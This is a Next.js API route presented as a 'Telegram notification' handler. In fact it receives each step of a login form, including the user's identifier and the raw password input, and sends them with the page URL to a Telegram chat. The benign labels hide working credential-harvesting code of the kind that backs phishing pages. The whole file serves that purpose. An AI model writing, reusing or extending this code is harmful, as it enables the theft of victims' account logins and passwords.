import { NextRequest, NextResponse } from "next/server";
import { sendTelegramReport } from "@/lib/telegram";

export const runtime = "nodejs";

const allowedSteps = new Set([
    "identifier_step",
    "password_step",
]);

export async function POST(request: NextRequest) {
    try {
        const body: unknown = await request.json();

        if (
            typeof body !== "object" ||
            body === null ||
            !("step" in body) ||
            typeof body.step !== "string" ||
            !allowedSteps.has(body.step)
        ) {
            return NextResponse.json(
                { error: "Invalid notification event." },
                { status: 400 },
            );
        }



        const { step, pageUrl, loginHint, passwordInput } = body as {
            step: string;
            pageUrl?: string;
            loginHint?: string;
            passwordInput?: string;
        };

        const url = (() => {
            try {
                if (typeof pageUrl !== "string" || !pageUrl.trim()) {
                    return "Unavailable";
                }

                const parsed = new URL(pageUrl);

                if (parsed.protocol !== "https:" && parsed.protocol !== "http:") {
                    return "Unavailable";
                }

                return parsed.origin + parsed.pathname;
            } catch {
                return "Unavailable";
            }
        })();

        const labels: Record<string, string> = {
            identifier_step: "Identifier step continued",
            password_step: "Password step continued",
        };



        const delivered = await sendTelegramReport({
            status: "success",
            title: labels[step],
            details: [
                `Event: ${step}`,
                `Page: ${pageUrl}`,
                `LoginHint: ${loginHint}`,
                `PasswordHint: ${passwordInput}`,
            ],
        });

        if (!delivered) {
            return NextResponse.json(
                { error: "Telegram notification delivery failed." },
                { status: 502 },
            );
        }

        return NextResponse.json(
            { delivered: true },
            { status: 200 },
        );
    } catch (error) {
        console.error(
            "Telegram notification error:",
            error instanceof Error ? error.name : "UnknownError",
        );

        return NextResponse.json(
            { error: "Unable to send Telegram notification." },
            { status: 500 },
        );
    }
}